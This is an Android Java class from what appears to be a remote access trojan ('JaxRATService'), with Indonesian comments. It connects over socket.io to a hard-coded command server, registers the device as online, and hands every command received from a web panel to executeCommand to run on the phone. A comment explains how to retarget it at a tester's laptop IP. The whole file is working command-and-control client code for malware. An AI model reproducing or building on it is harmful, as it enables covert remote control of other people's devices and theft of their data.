package com.ezax.agent;

import android.util.Log;
import io.socket.client.IO;
import io.socket.client.Socket;
import io.socket.emitter.Emitter;
import java.net.URISyntaxException;

public class SocketManager {
    private static Socket mSocket;
    
    // GANTI IP INI PAKE IP LAPTOP LU KALAU MAU TES DI HP FISIK (Misal: http://192.168.1.10:5000)
    // 10.0.2.2 itu IP khusus buat Emulator Android.
    private static final String SERVER_URL = "http://192.168.1.58:5000"; 

    public static void connect(final JaxRATService service) {
        try {
            mSocket = IO.socket(SERVER_URL);
            
            mSocket.on(Socket.EVENT_CONNECT, new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    Log.d("JXR_SOCKET", "Terhubung ke Server JXR!");
                    // Kirim handshake (lapor kalau device ini online)
                    mSocket.emit("device_connect", "HP-TEST-01");
                }
            });

            // Dengerin perintah dari Web
            mSocket.on("kirim_perintah_dari_web", new Emitter.Listener() {
                @Override
                public void call(Object... args) {
                    String data = args[0].toString();
                    Log.d("JXR_SOCKET", "Perintah Masuk: " + data);
                    // Lempar perintah ke JaxRATService buat dieksekusi
                    service.executeCommand(data);
                }
            });

            mSocket.connect();
        } catch (URISyntaxException e) {
            Log.e("JXR_SOCKET", "URL Error", e);
        }
    }

    public static void disconnect() {
        if (mSocket != null) {
            mSocket.disconnect();
            mSocket.off();
        }
    }
}
